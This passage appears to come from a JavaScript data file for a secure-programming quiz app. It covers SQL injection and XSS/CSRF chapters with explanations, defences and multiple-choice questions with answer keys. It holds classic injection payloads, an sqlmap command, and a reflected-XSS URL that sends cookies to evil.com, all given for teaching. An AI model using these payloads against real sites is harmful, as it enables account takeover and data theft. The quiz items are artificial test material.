        opts: ["Sniffing requires a wired network connection; replay attacks do not", "Sniffing captures traffic passively; Replay Attack resends a captured valid auth packet later", "Replay attacks require active communication; sniffing does not", "There is no meaningful difference between them"],
        ans: 1,
        exp: "Sniffing passively captures network traffic. A Replay Attack takes a captured valid authentication packet and retransmits it later to gain unauthorized access."
      },
      {
        q: "Which single defense specifically counters Rainbow Table attacks?",
        opts: ["Using strong, complex passwords", "Limiting login attempts", "Salting passwords before hashing", "Using SSL/TLS encryption"],
        ans: 2,
        exp: "Salting defeats rainbow tables completely — each user has a unique random salt, so precomputed hash→password mappings are useless without knowing each user's specific salt."
      },
      {
        q: "Where does Windows store hashed passwords?",
        opts: ["/etc/shadow", "C:\\Windows\\System32\\config\\SAM", "/etc/passwd", "C:\\Users\\AppData\\Passwords.db"],
        ans: 1,
        exp: "Windows stores hashed passwords in the SAM (Security Account Manager) file. The SYSTEM file contains the boot key needed to decrypt the SAM database."
      },
      {
        q: "OAuth/SSO (Single Sign-On) introduces which unique security risk?",
        opts: ["Passwords are stored in plaintext", "Single point of failure — if the provider goes down, all linked services are inaccessible", "Users must remember more passwords than before", "Session cookies cannot be secured properly"],
        ans: 1,
        exp: "SSO creates a single point of failure — if the identity provider goes down, users cannot access any linked service. Third parties also accumulate data across all linked sites."
      },
    ]
  },

  {
    id: 5, icon: "💉", color: "#ef4444", bg: "#450a0a",
    title: "SQL Injection Protection",
    subtitle: "Attack Types, Parameterized Queries, Countermeasures",
    badge: "Critical",
    sections: [
      "SQL Injection Statistics","SQL Language Review (DDL/DML/DCL)",
      "How SQLi Works — Step by Step","SQLi Attack Avenues (5 types)",
      "Consequences — CIA Impact","In-Band Attacks (Tautology, UNION, Comment)",
      "Blind/Inferential Attacks (Boolean, Time-based)",
      "Manual & Automatic Detection","Input Validation (Blacklist/Whitelist/Escape)",
      "Parameterized Queries — Java & PHP","Stored Procedures — Still Vulnerable",
      "Output Validation","Error Handling","5 Impact Mitigation Strategies"
    ],
    readme: `# Topic 5 — Protecting Against SQL Injection

## Learning Outcomes
1. Explain SQL Injection Attack concepts, methodology, and techniques
2. Perform different types of SQL injection attacks
3. Describe methods to protect against SQL injection
4. Practice Input Validation for Secure Programming

---

## SQL Injection Statistics

- **Ranked #1** in total number of attack incidents
- Represents **~65% of all web application attacks** *(State of the Internet Report, 2019)*
- **18.5 million websites** infected every week

---

## SQL Language Review

\`\`\`sql
DDL (Data Definition Language):  CREATE TABLE, DROP TABLE, ALTER TABLE
DML (Data Manipulation Language): SELECT, INSERT, UPDATE, DELETE
DCL (Data Control Language):     GRANT, REVOKE, COMMIT
\`\`\`

Supported by: MS SQL, MySQL, Oracle Database, AWS RDS, PostgreSQL

---

## How SQL Injection Works

\`\`\`sql
-- VULNERABLE application query (string concatenation)
SELECT * FROM users
WHERE username = '' + txtusn.text + ''
AND  password  = '' + txtpass.text + '';

-- NORMAL: user enters  Admin / correctPassword
SELECT * FROM users WHERE username='Admin' AND password='correctPassword';
-- → Returns Admin's account record ✓

-- ATTACK: attacker enters   x' OR '1'='1   as the password
SELECT * FROM users WHERE username='Admin' AND password='x' OR '1'='1';
-- '1'='1' is ALWAYS TRUE → entire WHERE clause = TRUE → auth bypassed!

-- COMMENT BYPASS: attacker enters  admin'--
SELECT * FROM users WHERE username='admin'-- AND password='anything';
-- Everything after -- is a SQL comment → password check is completely skipped!
\`\`\`

---

## SQLi Attack Avenues

| Avenue | Description | Example |
|--------|-------------|---------|
| **User Input** | Any text field that is sent to the database | Login forms, search boxes, registration fields |
| **Server Variables** | HTTP headers intercepted via proxy (MITM) | User-Agent, X-Forwarded-For, Referer headers |
| **Second-Order Injection** | Malicious data stored first, triggered later when retrieved and used in a query | Profile name → used in stored procedure → triggers injection |
| **Cookies** | Cookie values used in DB queries server-side | Session ID cookie queried against user database |
| **Physical User Input** | Input outside web requests | QR codes, barcodes, RFID data fed into DB queries |

---

## Consequences of SQL Injection

### Confidentiality Impact
- Authentication bypass — log in without knowing the password
- Information disclosure — read data from any table
- Dump entire database contents including hashed passwords

### Integrity Impact
- Tamper with existing data (modify records, update salaries)
- Add fake records to tables
- Delete entire tables or databases (\`DROP TABLE\`)

### Availability Impact
- Launch Denial-of-Service attacks via resource-heavy queries
- Execute arbitrary OS-level commands (e.g., \`xp_cmdshell\` in MS SQL)

### Vulnerable Systems
Web applications, mobile apps, IoT devices, ITS/smart cities, Industry 4.0, cyber-physical systems, healthcare

---

## Types of SQL Injection Attacks

### In-Band Attacks (result returned directly to attacker)

\`\`\`sql
-- 1. Tautology: make WHERE clause always evaluate to TRUE
SELECT * FROM users WHERE id=1 OR 1=1;
-- 1=1 is always TRUE → returns ALL rows, bypassing any filters

-- 2. UNION Attack: append additional SELECT to extract other tables
SELECT name FROM products WHERE id=1
UNION SELECT password FROM users;
-- Results from BOTH queries returned together

-- 3. Comment / End-of-Line Injection: terminate query early
SELECT * FROM users WHERE id=1; DROP TABLE users;--
-- Everything after -- is ignored → entire users table is DELETED!
\`\`\`

### Blind / Inferential Attacks (no direct output — infer from behavior)

\`\`\`sql
-- Boolean-based: ask true/false questions, observe different page responses
-- Binary search to extract data character by character
UNION SELECT 'a' FROM users
WHERE username='Admin'
AND SUBSTRING(Password, 1, 1) > 'm'--;
-- If page loads normally → first char of password is > 'm'

-- Time-based: inject time delays to infer true/false
SELECT * FROM table WHERE id=1; SLEEP(3);--
-- If response takes 3+ seconds → query executed → injection works
-- Use: IF(condition, SLEEP(3), 0) to extract data bit by bit
\`\`\`

---

## Detecting SQLi Vulnerabilities

### Manual Detection
1. Enter single quote \`'\` and double quote \`"\` in all input fields — watch for database error messages (error reveals table/column names!)
2. Submit boolean conditions: \`OR 1=1\` vs \`OR 1=2\` — different page responses = vulnerability
3. Check URL parameters (GET requests), form data (POST), and HTTP headers
4. Review source code for string concatenation in SQL queries

### Automatic Detection
- **SQLmap**: automates detection and exploitation of SQLi flaws
  - \`sqlmap -u "http://target.com/?id=1" --dbs\` → enumerate databases
- **Web Application Scanners**: OWASP ZAP, Burp Suite Scanner, Nikto

---

## Countermeasures — Prevention

### 1. Input Validation

**Blacklisting** — block known bad characters (WEAK — not comprehensive alone):
- List all possible dangerous characters
- Numerical fields don't need \`'\` or \`"\`
- Problem: hard to enumerate all bad chars; can conflict with functional requirements

**Whitelisting** — only allow known-good values (STRONGER):
- Use regular expressions to define valid input patterns
- Problem: list can grow very large; use regex instead

**Escaping** — transform dangerous characters into safe equivalents:
- \`escape("'") → "''"\` (single quote becomes two single quotes — interpreted as data, not syntax)

> **Blacklisting alone is insufficient.** Attackers find workarounds. Use as one layer among many.

### 2. Parameterized Queries / Prepared Statements (BEST PRACTICE)

\`\`\`java
// VULNERABLE: string concatenation — user input modifies query structure
query = "SELECT * FROM users WHERE user='" + username + "'";

// SAFE (Java): Prepared Statement with bind variables
PreparedStatement stmt = conn.prepareStatement(
    "SELECT * FROM users WHERE username = ? AND password = ?"
);
stmt.setString(1, username);  // ? placeholder always treated as DATA
stmt.setString(2, password);  // never interpreted as SQL syntax

// SAFE (PHP): PDO with named parameters
$stmt = $pdo->prepare("SELECT * FROM users WHERE username = :user");
$stmt->execute(['user' => $username]);
\`\`\`

> **IMPORTANT**: Stored procedures are NOT automatically safe! Must still use bind variables inside stored procedures to prevent injection.

### 3. Output Validation
- Verify output matches expected format before sending to client
- Ensure output does not contain sensitive data that should not be exposed
- May be integrated with Access Control mechanisms

### 4. Error Handling
- **Error-based SQLi** relies on database error messages revealing schema information (table names, column names)
- **Never show raw database errors to users** — they reveal the structure of your database
- Log technical errors server-side; show only generic messages to users ("An error occurred — please try again")
- Use Try...Catch blocks in all database access code

---

## Mitigating the Impact of SQL Injection

| Strategy | What It Is | How to Implement |
|----------|-----------|-----------------|
| **Schema & Info Leakage** | Protect database structure from exposure | Generic error messages to users; technical details logged privately for debugging |
| **Limiting Privileges** | Apply Least Privilege to DB accounts | Application DB account should NOT have DROP TABLE, CREATE TABLE, or admin rights |
| **Encrypt Sensitive Data** | Data unreadable even if successfully stolen | Encrypt sensitive columns (SSN, credit cards, passwords) — attacker only gets ciphertext |
| **Harden DB Server & Host OS** | Reduce the attack surface of the DB itself | Keep software updated, disable xp_cmdshell, restrict server access, network controls |
| **Applying Input Validation** | Prevent injection at the point of entry | Prepared statements, parameterized queries, allow-lists for all user-supplied input |`,
    questions: [
      {
        q: "Which SQL injection payload makes a WHERE clause always evaluate to TRUE?",
        opts: ["' OR 1=0 --", "x' OR '1'='1", "SELECT * FROM users", "DROP TABLE users"],
        ans: 1,
        exp: "The payload x' OR '1'='1 makes the WHERE clause always TRUE because '1'='1' is always true — this bypasses authentication without knowing any password."
      },
      {
        q: "What percentage of web application attacks does SQL injection represent?",
        opts: ["About 25%", "About 40%", "About 65%", "About 90%"],
        ans: 2,
        exp: "SQL injection represents nearly two-thirds (~65%) of all web application attacks according to the 2019 State of the Internet report."
      },
      {
        q: "What is the BEST defense against SQL injection?",
        opts: ["Input blacklisting only", "Parameterized queries / prepared statements", "Encrypting the database", "Using a Web Application Firewall (WAF)"],
        ans: 1,
        exp: "Parameterized queries (prepared statements) are the best defense — bind variables are guaranteed to be interpreted as DATA, never as SQL syntax, regardless of their content."
      },
      {
        q: "In Time-based Blind SQL injection, how does the attacker extract information?",
        opts: ["By reading error messages from the database", "By observing differences in the page content returned", "By measuring response delays using SLEEP() commands", "By using UNION to append SELECT queries"],
        ans: 2,
        exp: "Time-based blind SQLi uses SLEEP() to cause deliberate delays. If the condition is true, response is delayed — the attacker infers data bit by bit without any visible output."
      },
      {
        q: "Why is error handling critically important for SQL injection prevention?",
        opts: ["Database errors significantly slow down performance", "Database error messages can reveal table names, column names, and schema to attackers", "Error handling prevents SQL syntax mistakes by developers", "Database errors are only relevant during development"],
        ans: 1,
        exp: "Error-based SQL injection relies on database error messages to reveal the database structure. Never display raw DB errors to users — always show generic messages."
      },
      {
        q: "What is Second-Order SQL injection?",
        opts: ["An attack that uses two SQL queries simultaneously", "Malicious data is stored first, then triggered later when retrieved and used in a query", "An attack targeting two different databases at once", "Using UNION to combine the results of two SELECT statements"],
        ans: 1,
        exp: "Second-order injection stores malicious input that appears safe initially, but is triggered later when that stored data is retrieved and used unsanitized in a subsequent SQL query."
      },
      {
        q: "Are stored procedures automatically safe from SQL injection?",
        opts: ["Yes — stored procedures always sanitize input automatically", "No — stored procedures can still be vulnerable if they don't use bind variables", "Yes — stored procedures execute in a separate security context", "No — stored procedures should never be used in secure applications"],
        ans: 1,
        exp: "FALSE — stored procedures are NOT automatically safe. Without bind variables, an attacker can specify admin'-- as a username and bypass authentication even inside stored procedures."
      },
      {
        q: "What does the UNION keyword enable in an SQL injection attack?",
        opts: ["Permanently combines two tables together", "Appends additional SELECT results to extract data from other database tables", "Updates multiple database rows at once", "Creates a union of user permissions across roles"],
        ans: 1,
        exp: "UNION SQLi appends an additional SELECT query to the original, allowing the attacker to extract data from other tables (like the users table with password hashes) not intended to be exposed."
      },
      {
        q: "Which SQLi countermeasure helps protect data even if injection successfully occurs?",
        opts: ["Input validation", "Parameterized queries", "Encrypting sensitive data stored in the database", "Proper error handling"],
        ans: 2,
        exp: "Encrypting sensitive data means even if an attacker successfully extracts data via SQL injection, they only obtain ciphertext — unreadable without the decryption key."
      },
      {
        q: "What does 'Limiting Privileges' mean as a SQL injection mitigation strategy?",
        opts: ["Limiting how many SQL queries can run per second", "The app's DB account should only have minimum permissions needed — not DROP TABLE or admin rights", "Restricting which database tables can be created by developers", "Limiting the number of simultaneous database connections"],
        ans: 1,
        exp: "Limiting Privileges (Least Privilege): the application's DB account should NOT have admin permissions like DROP TABLE. This limits the potential damage if a SQL injection attack succeeds."
      },
    ]
  },

  {
    id: 6, icon: "⚡", color: "#14b8a6", bg: "#134e4a",
    title: "Cross-Site Scripting (XSS)",
    subtitle: "Reflected, Stored, DOM-based XSS, CSRF & Prevention",
    badge: "Web Attack",
    sections: [
      "What is XSS — OWASP Definition","XSS Impact (7 types)",
      "Common Injection Locations","Document Object Model (DOM)",
      "Same-Origin Policy (SOP)","Server XSS vs Client XSS",
      "Reflected XSS (Non-Persistent)","Stored XSS (Persistent)",
      "DOM-Based XSS (Client-Side)","Detecting XSS Vulnerabilities",
      "Cross-Site Request Forgery (CSRF)","CSRF Attack Scenario",
      "Cross-Site Script Inclusion (XSSI)","HTTP Authentication Methods",
      "7 Prevention Techniques","Input Validation vs Output Sanitization"
    ],
    readme: `# Topic 6 — Protecting Against Cross-Site Scripting (XSS)

## Learning Outcomes
1. Explain Cross-Domain Security in Web Applications Attack Concepts
2. Perform different types of Cross-Site Scripting attacks
3. Describe methods to protect against XSS attacks
4. Practice Input Validation for Secure Programming

---

## What Is XSS?

**OWASP Definition**: "Cross-Site Scripting attacks are a type of injection, in which malicious scripts are injected into otherwise benign and trusted websites. XSS attacks occur when an attacker uses a web application to send malicious code, generally in the form of a browser side script, to a different end user."

- Attacker injects malicious **client-side code** (JavaScript, HTML, VBScript, Flash) into pages served by a legitimate server
- Victim's browser **executes the malicious code** because it trusts the server
- Attacker can perform operations (e.g., money transfers) **on behalf of the victim** — this is session hijacking
- **XSS is the most prevalent and pernicious web application security issue**

### Quick Test Payloads
\`\`\`javascript
// From browser address bar (Chrome, Firefox):
javascript:alert("XSS Test");
javascript:alert(document.cookie);  // ← steals session cookies!

// Injected into input fields:
<script>alert("XSS Test")</script>
\`\`\`

---

## XSS Impact

| Impact Type | Description |
|-------------|-------------|
| **Session Hijacking** | Steal session cookies → full account takeover |
| **False Requests (CSRF)** | Perform transactions on behalf of victim |
| **Credential Harvest** | Create fake login fields on the trusted page |
| **Redirection** | Redirect users to malicious/phishing sites |
| **Data Theft** | Steal confidential information visible on the page |
| **Malware Execution** | Execute malicious code on end-user's system via active scripting |
| **Defacement** | Insert hostile or inappropriate content into the page |

> XSS attacks **add validity to phishing attacks** — the malicious script runs from a trusted domain, making it appear completely legitimate.

---

## Common XSS Injection Locations

Any data field returned to the client is potentially injectable:
- Search fields that echo search strings back to the user
- Input fields that reflect user data in the response
- Error messages that include user-supplied text
- Hidden fields containing user-supplied data
- Message boards, comment sections, forums, free-form text fields
- HTTP headers (User-Agent, Referer) when displayed in admin panels
- Any page that displays user-supplied data without proper encoding

---

## Document Object Model (DOM)

The W3C DOM is a platform-neutral interface allowing programs and scripts to dynamically access and update the content, structure, and style of a document.

**JavaScript via the DOM can**:
- Change all HTML elements and attributes in the page
- Change all CSS styles in the page
- Remove existing HTML elements and attributes
- Add new HTML elements and attributes
- React to all existing HTML events; create new events

---

## Same-Origin Policy (SOP)

**Origin = Scheme (http/https) + Hostname + Port** *(the URL path is NOT considered part of the origin)*

Scripts can only access cookies, DOM objects, and properties from documents of the same origin.

\`\`\`
Reference URL: https://example.com:443/page.html

https://example.com/other-page    ✓ SAME ORIGIN  (same scheme, host, port)
http://example.com/page           ✗ DIFFERENT    (different scheme: http vs https)
https://sub.example.com/page      ✗ DIFFERENT    (different hostname)
https://example.com:8080/page     ✗ DIFFERENT    (different port: 8080 vs 443)
\`\`\`

> XSS **bypasses SOP** by injecting malicious code that runs **within the trusted origin itself** — so the script has full access to that origin's cookies, DOM, and resources.

---

## Server XSS vs Client XSS

| Type | Source | Description |
|------|--------|-------------|
| **Server XSS** | Server HTTP response | Untrusted user-supplied data is included in an HTTP response generated by the server |
| **Client XSS (DOM-based)** | Client-side JavaScript | Untrusted data is used to update the DOM via unsafe JavaScript calls on the client side |

---

## Types of XSS Attacks

### 1. Reflected XSS (Non-Persistent)
- Malicious content from a user request is **immediately reflected** in the server's response
- The script is **never stored** on the server — it lives only in the crafted URL
- **Requires social engineering** — the victim must click the malicious link
- Runs with the browser privileges of the victim

\`\`\`html
<!-- Attacker crafts this URL and sends it to victim: -->
https://legit.com/search?q=<script>document.location='http://evil.com/?c='+document.cookie</script>

<!-- WebGoat lab example — enter in search field: -->
larry<script>alert("Dangerous");</script>
\`\`\`

**Detection**: Submit random values; check if they appear reflected in the response. Use Burp Suite Intruder/Repeater.

**Block**: Validate all input server-side; never reflect unvalidated user input in HTTP responses.

---

### 2. Stored XSS (Persistent)
- Malicious content is **stored on the server** (database, file system, or other storage)
- Executes when **any user** loads the affected page — no crafted link needed
- **No social engineering required** — makes this the MOST DANGEROUS XSS type
- Common locations: message boards, profile fields, comments, reviews

\`\`\`html
<!-- Attacker (Bruce) saves this in their profile's Street field: -->
<script language="javascript" type="text/javascript">alert("Ha Ha Ha");</script>
<script>alert(document.cookie);</script>

<!-- When David views Bruce's profile, the script executes in David's browser -->
<!-- David simply browsed to a profile — he never clicked any malicious link -->
\`\`\`

**Block**: Scrub all inputs before storage; Output Encoding when displaying; HTML Sanitization; Safe DOM Sinks.

---

### 3. DOM-Based XSS (Client-Side XSS)
- Application contains JavaScript that processes data from an **untrusted source unsafely**
- Usually writes untrusted data back to the DOM via dangerous APIs: \`innerHTML\`, \`document.write()\`, \`outerHTML\`
- Most common source: the URL, typically accessed via \`window.location\`
- **Key difference**: the payload is **never sent to the server** — entirely client-side
- Similar to Reflected XSS — requires social engineering; runs with victim's browser privileges

---

## Cross-Site Request Forgery (CSRF / XSRF)

CSRF tricks the victim into making HTTP requests to a site where they're authenticated. The browser automatically sends cookies — the server cannot distinguish a forged CSRF request from a legitimate one.

\`\`\`html
<!-- Malicious page at hackerhome.org contains: -->
<img src="http://mybank.com/sendFunds.do?acctId=123456&amount=5000" width="1" height="1"/>

<!-- When victim visits the malicious page:
  1. Browser sees <img> tag → automatically makes GET request to mybank.com
  2. Browser auto-sends victim's mybank.com authentication session cookie
  3. mybank.com receives the request with valid cookie → treats it as legitimate
  4. $5000 transfer executes on behalf of the victim!

  Note: Malicious page CANNOT read the bank response (SOP blocks this)
        but it CAN trigger the request — that's all it needs! -->
\`\`\`

### CSRF Impacts on Web Applications
- Update profile information without the user's knowledge
- Send or post messages on behalf of the user
- Financial or e-commerce transactions — unauthorized fund transfers
- Store any data on behalf of the user

---

## Cross-Site Script Inclusion (XSSI)

- \`<script>\` tags specifically allow loading scripts from other domains (unlike XMLHttpRequest)
- XSSI allows **sensitive data leakage** across origin or cross-domain boundaries
- Similar to CSRF, but goal is to **steal data** from authenticated sessions rather than perform actions
- Uses JavaScript on the client side to leak sensitive data

**Prevention**: Authentication via Action Token, restriction to POST requests only.

---

## HTTP Authentication Methods

| Method | How It Works | Storage | Notes |
|--------|-------------|---------|-------|
| **HTTP Authentication** | Credentials supplied in the Authorization HTTP header with every request | Browser memory or disk | Stateless; credentials re-sent on every request |
| **Cookie Authentication** | User logs in via HTML form; server issues session token in Set-Cookie header; browser auto-returns cookie | Browser cookie store | Most common method; session token maps to server-side session data |
| **Hidden-Form Authentication** | Less common — credentials in hidden form fields | HTML form | Not recommended; easily intercepted |

---

## Detecting & Preventing XSS Vulnerabilities

### Detection Steps
1. **Test every entry point** — submit random alphanumeric values, check if reflected in response
2. **Determine reflection context** — is input inside an HTML attribute? Script tag? URL? Comment?
3. **Test candidate payloads** — use Burp Suite Repeater to modify requests and review responses
4. **Automate with Burp Intruder** — test multiple entry points systematically

### 7 Prevention Techniques

| Technique | What It Does | Example |
|-----------|-------------|---------|
| **Input Validation** | Reject or sanitize input — validate type, length, format, range | Only allow alphanumeric in name fields; reject \`<script>\` |
| **Output Encoding** | Encode all output before rendering — convert special chars to HTML entities | \`<\` → \`&lt;\`, \`>\` → \`&gt;\`, \`"\` → \`&quot;\` |
| **HTML Escaping** | Convert HTML special characters to their safe printable equivalents | Prevents script tags from being interpreted as executable code |
| **HTML Sanitization** | Strip all HTML markup from user-supplied content | Remove all tags; allow only a safe whitelist if rich text is needed |
| **Safe Sinks (DOM)** | Use safe DOM APIs that don't interpret HTML as markup | Use \`textContent\` not \`innerHTML\`; use \`createElement\` not \`document.write()\` |
| **Content Security Policy (CSP)** | Browser-level HTTP header whitelist of allowed script sources | \`Content-Security-Policy: script-src 'self'\` — blocks all external scripts |
| **CSRF Tokens** | Unique unpredictable token per session embedded in all forms | Forged CSRF requests from other sites won't have the valid token |

> **Best Practice**: Do BOTH input validation AND output encoding. Validate input at entry to reject obvious attacks; encode at output as the final safety net in case anything slips through.`,
    questions: [
      {
        q: "What makes XSS particularly dangerous compared to other attacks?",
        opts: ["It only affects server-side code and databases", "The victim's browser trusts and executes the injected malicious code", "It requires administrative access to the target server to exploit", "It only works on outdated browsers like Internet Explorer"],
        ans: 1,
        exp: "XSS is dangerous because the client browser inherently trusts the server — it executes all scripts received from the server without question, even if those scripts were injected by an attacker."
      },
      {
        q: "Which type of XSS does NOT require social engineering to compromise victims?",
        opts: ["Reflected XSS (Non-Persistent)", "DOM-based XSS (Client-Side)", "Stored XSS (Persistent)", "All XSS types require social engineering"],
        ans: 2,
        exp: "Stored XSS stores malicious content on the server — any user who simply views the affected page is compromised without needing to click any special link or receive any message."
      },
      {
        q: "What defines the 'origin' in the Same-Origin Policy?",
        opts: ["The full URL including the path and query string", "The scheme (http/https), hostname, and port number only", "Only the domain name without subdomain or port", "The IP address of the server"],
        ans: 1,
        exp: "SOP origin = scheme (http/https) + hostname + port. The URL path is NOT considered part of the origin. Scripts can only access resources from documents with the same scheme+hostname+port."
      },
      {
        q: "In a CSRF attack, how does the browser inadvertently assist the attacker?",
        opts: ["It disables the same-origin policy when loading images", "It automatically sends cookies for the target domain with every request", "It executes malicious JavaScript from any source", "It stores the attacker's payload in localStorage"],
        ans: 1,
        exp: "The browser automatically sends all cookies for a domain with every request to that domain — including session cookies. The server cannot distinguish a forged CSRF request from a legitimate user request."
      },
      {
        q: "Which DOM API should you use instead of innerHTML to prevent DOM-based XSS?",
        opts: ["outerHTML", "document.write()", "textContent", "insertAdjacentHTML"],
        ans: 2,
        exp: "textContent safely sets text content without interpreting HTML markup. innerHTML interprets HTML and can execute injected scripts. Always use textContent/createElement instead of innerHTML/document.write()."
      },
      {
        q: "What does output encoding convert the '<' character to?",
        opts: ["(lt)", "[less-than]", "&lt;", "&#60 exclusively"],
        ans: 2,
        exp: "Output encoding converts < to &lt;, > to &gt;, and \" to &quot;. These HTML entities display the characters visually but browsers don't interpret them as HTML structure or executable code."
      },
      {
        q: "In DOM-based XSS, what is the key difference from Reflected XSS?",
        opts: ["DOM XSS requires physical access to the server", "DOM XSS payload is never sent to the server — it is entirely processed client-side", "DOM XSS only works on mobile browsers", "DOM XSS does not require the same-origin policy to be present"],
        ans: 1,
        exp: "DOM-based XSS is entirely client-side — the malicious payload is processed by client-side JavaScript and written to the DOM without the payload ever being transmitted to the server."
      },
      {
        q: "What does a Content Security Policy (CSP) header provide?",
        opts: ["Encrypts all web traffic between client and server", "A browser-level whitelist of allowed script sources — blocking external scripts", "Validates all user input before processing on the server", "Securely stores session tokens in the browser"],
        ans: 1,
        exp: "CSP is a browser-level HTTP security mechanism that whitelists allowed sources for scripts, styles, and other resources. 'script-src self' blocks all externally loaded scripts."
      },
      {
        q: "How does XSSI differ from CSRF in its goal?",
        opts: ["XSSI uses form submissions; CSRF uses image tags", "XSSI aims to steal/leak sensitive data; CSRF aims to perform unauthorized actions", "XSSI requires the victim to be logged in; CSRF does not", "XSSI works without the same-origin policy; CSRF requires it"],
        ans: 1,
        exp: "CSRF performs unauthorized actions (fund transfers, profile changes) on behalf of the victim. XSSI uses the <script> tag to leak sensitive data from authenticated sessions across origin boundaries."
      },
      {
        q: "What is the best combined approach for preventing XSS?",
        opts: ["Blacklisting dangerous characters only", "Output encoding only — applied at the display layer", "Input validation AND output encoding together", "Using HTTPS to encrypt all web traffic"],
        ans: 2,
        exp: "Best practice is BOTH: input validation rejects malicious input at entry, AND output encoding encodes at display as a final safety net. If something slips through validation, encoding prevents it from executing."
      },
    ]
  },
];

export const ALL_QUESTIONS = CHAPTERS.flatMap(ch =>
  ch.questions.map(q => ({
    ...q,
    chapter: ch.title,
    chapterIcon: ch.icon,
    chapterColor: ch.color,
    chapterId: ch.id,
  }))
);
